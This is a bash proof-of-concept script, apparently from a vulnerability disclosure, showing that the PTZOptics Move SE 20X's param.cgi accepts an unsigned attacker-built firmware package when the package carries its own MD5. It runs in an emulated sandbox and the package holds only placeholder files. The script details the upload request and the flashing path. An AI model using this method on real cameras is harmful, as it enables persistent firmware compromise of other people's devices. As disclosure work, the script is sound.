#!/usr/bin/env bash
# B05-08 (PTZOptics Move SE 20X) - Level-2 PoC: run the UNMODIFIED vendor /customer/www/cgi-bin/param.cgi
# under qemu-arm inside a bwrap jail and feed it the firmware-upload request.
#
#   usage: l2_param_cgi.sh <extracted_workdir from unpack.py> <jail_dir (new)> <out_dir (new)>
#
# The jail maps the vendor partitions where the device has them (/customer, /config, /data_ext) plus
# an empty /data (factory-default passwd.conf) and /userdata. /usr/bin/md5sum is the HOST binary because
# param.cgi runs it through popen(); everything else is vendor code. The vendor's own busybox `unzip`
# (armhf) is then run exactly like the `upgrade` daemon does (unzip -o <pkg> -d /).
set -uo pipefail
W=$1; J=$2; O=$3
umask 077; ulimit -c 0
rm -rf "$J" "$O"; mkdir -p "$J"/{dev,proc,tmp,etc,data,userdata,usr/bin,rootfs} "$O"
cp -al "$W/customer/." "$J/customer/"; cp -al "$W/miservice/." "$J/config/"; cp -al "$W/data_ext/." "$J/data_ext/"
for d in lib usr etc bin sbin; do cp -al "$W/rootfs/$d" "$J/rootfs/$d"; done
cp "$W/customer/conf_backup/passwd.conf" "$J/data/"
ln -s /usr/bin/md5sum "$J/usr/bin/md5sum"
export J O
python3 -I - "$O" <<'PY'
import hashlib, sys, zipfile
from pathlib import Path
O = Path(sys.argv[1])
pkg = O / "V60SS_F63.HI_V9.1.44_poc.img"          # attacker-built, unsigned look-alike of the container
with zipfile.ZipFile(pkg, "w", zipfile.ZIP_STORED) as zf:
    zf.writestr("dev/MBOOT", "B05-08 PoC: attacker-controlled IPL placeholder\n")
    zf.writestr("dev/RECOVER", "B05-08 PoC: attacker-controlled recovery kernel placeholder\n")
    zf.writestr("dev/rootfs-recovery.img_s", "B05-08 PoC: attacker-controlled recovery rootfs\n")
    zf.writestr("dev/compatible_version_flag", "")
    zf.writestr("userdata/upgrade.img", "B05-08 PoC: inner package placeholder\n")
    zf.writestr("etc/poc_marker_B05-08", "B05-08 PoC marker: unzipped over / by the vendor updater\n")
md5 = hashlib.md5(pkg.read_bytes()).hexdigest()
(O / "md5.txt").write_text(md5 + "\n")

def multipart(fields, files, b="B05-08pocboundary"):
    out = b""
    for k, v in fields:
        out += f'--{b}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode()
    for k, (fn, d) in files:
        out += (f'--{b}\r\nContent-Disposition: form-data; name="{k}"; filename="{fn}"; '
                f'\r\nContent-Type: application/octet-stream\r\n\r\n').encode() + d + b"\r\n"
    return out + f"--{b}--\r\n".encode()

(O / "body_bad.bin").write_bytes(multipart([("Content-MD5", "0" * 32)], [("filename", (pkg.name, pkg.read_bytes()))]))
(O / "body_ok.bin").write_bytes(multipart([("Content-MD5", md5)], [("filename", (pkg.name, pkg.read_bytes()))]))
PY
CT='multipart/form-data; boundary=B05-08pocboundary'
PKG=V60SS_F63.HI_V9.1.44_poc.img
BB='/rootfs/bin/busybox'                 # vendor busybox 1.20.2 (armhf), run under qemu-arm
injail() {   # injail <qemu args...>   (same jail for every command; $O is visible read-only as /poc)
  bwrap --bind "$J" / --bind "$J/dev" /dev --dev-bind-try /dev/null /dev/null --dev-bind-try /dev/zero /dev/zero \
    --dev-bind-try /dev/urandom /dev/urandom --dev-bind-try /dev/tty /dev/tty --ro-bind /proc /proc --tmpfs /tmp --ro-bind "$O" /poc --ro-bind /usr /usr \
    --ro-bind /lib /lib --ro-bind /lib64 /lib64 --ro-bind /bin /bin --ro-bind /sbin /sbin --die-with-parent \
    --unshare-user --unshare-pid --unshare-net --unshare-ipc --unshare-uts --unshare-cgroup --chdir / -- \
    /usr/bin/qemu-arm -L /rootfs "$@"
}
CGIENV=(-E 'LD_LIBRARY_PATH=/config/lib:/customer/lib:/data_ext' -E REQUEST_METHOD=POST
  -E "CONTENT_TYPE=$CT" -E REMOTE_ADDR=192.168.100.1 -E GATEWAY_INTERFACE=CGI/1.1 -E SERVER_PROTOCOL=HTTP/1.1
  -E SERVER_SOFTWARE=lighttpd/1.4.56 -E SERVER_NAME=192.168.100.88 -E REQUEST_URI=/cgi-bin/param.cgi
  -E SCRIPT_NAME=/cgi-bin/param.cgi -E QUERY_STRING= -E HTTP_COOKIE=)
echo "# B05-08 Level-2 PoC - unmodified vendor param.cgi under $(qemu-arm --version | head -1) in a bwrap jail"
echo "# date: $(date '+%Y-%m-%d %H:%M:%S %z')   param.cgi sha256: $(sha256sum "$J/customer/www/cgi-bin/param.cgi" | cut -d' ' -f1)"
echo "# attacker-built unsigned package: $PKG ($(stat -c %s "$O/$PKG") bytes), its own Content-MD5 = $(cat "$O/md5.txt")"
echo
echo '== 1. upload with a WRONG Content-MD5 (000...000) =='
echo "\$ param.cgi < body_bad.bin   # multipart: Content-MD5=000...000 ; filename=$PKG"
injail "${CGIENV[@]}" -E "CONTENT_LENGTH=$(stat -c %s "$O/body_bad.bin")" -- /customer/www/cgi-bin/param.cgi \
  < "$O/body_bad.bin" > "$O/1_bad.out" 2> "$O/1_bad.err"; echo "exit $?"
cat "$O/1_bad.out"; echo
injail "${CGIENV[@]}" -E "CONTENT_LENGTH=$(stat -c %s "$O/body_bad.bin")" -- $BB sh -c \
  'cd /; /customer/www/cgi-bin/param.cgi < /poc/body_bad.bin >/dev/null 2>&1; echo "-- same sandbox, after return: ls -l /userdata /dev/mtd_upgrade"; ls -l /userdata; ls -l /dev/mtd_upgrade'
echo
echo '== 2. upload of the UNSIGNED attacker package with its own (correct) Content-MD5 =='
echo "\$ param.cgi < body_ok.bin    # multipart: Content-MD5=$(cat "$O/md5.txt") ; filename=$PKG"
injail "${CGIENV[@]}" -E "CONTENT_LENGTH=$(stat -c %s "$O/body_ok.bin")" -- /customer/www/cgi-bin/param.cgi \
  < "$O/body_ok.bin" > "$O/2_ok.out" 2> "$O/2_ok.err"; echo "exit $?"
cat "$O/2_ok.out"; echo
injail "${CGIENV[@]}" -E "CONTENT_LENGTH=$(stat -c %s "$O/body_ok.bin")" -- $BB sh -c '
  cd /; /customer/www/cgi-bin/param.cgi < /poc/body_ok.bin >/dev/null 2>&1
  echo "-- same sandbox, after return: ls -l /userdata /dev/mtd_upgrade /dev/onvif_upgrade_flag ; md5sum"
  ls -l /userdata /dev/mtd_upgrade /dev/onvif_upgrade_flag 2>&1; md5sum /userdata/'"$PKG"'; echo "uid $(id -u)"'
echo
echo '== 3. what the vendor `upgrade` daemon does when it sees /dev/mtd_upgrade =='
echo "# upgrade.c mtd_upgrade_func -> emmc_upgrade_NT98530: execl(\"/usr/bin/unzip\",\"unzip\",\"-o\",pkg,\"-d\",\"/\")"
echo "\$ unzip -o /userdata/$PKG -d /      # vendor busybox unzip, as the daemon invokes it"
injail -E 'LD_LIBRARY_PATH=/customer/lib' -- $BB unzip -o "/userdata/$PKG" -d /; echo "exit $?"
injail -E 'LD_LIBRARY_PATH=/customer/lib' -- $BB sh -c '
  echo "-- files now present in / (live rootfs) and /dev:"; ls -l /dev/MBOOT /dev/RECOVER /dev/rootfs-recovery.img_s /dev/compatible_version_flag /userdata/upgrade.img /etc/poc_marker_B05-08
  echo "-- cat /dev/MBOOT:"; cat /dev/MBOOT' || true
echo
echo '== 4. the gate the daemon runs before flashing (check_allow_upgrade.sh mode 4) =='
injail -E 'LD_LIBRARY_PATH=/customer/lib' -- $BB sh -c '
  cd /dev; /customer/check_allow_upgrade.sh 4 '"$PKG"'; echo "check_allow_upgrade.sh exit $?   (1 = upgrade allowed)"' || true
echo "# next in the daemon: dd if=/dev/MBOOT of=/dev/mmcblk0boot0, dd if=/dev/RECOVER of=/dev/mmcblk0p4,"
echo "#   dd if=/dev/rootfs-recovery.img_s of=/dev/mmcblk0p5, fw_setenv upgrade 1, sync && reboot - no eMMC is"
echo "#   attached to this jail, so these writes are not executed here (see README)."
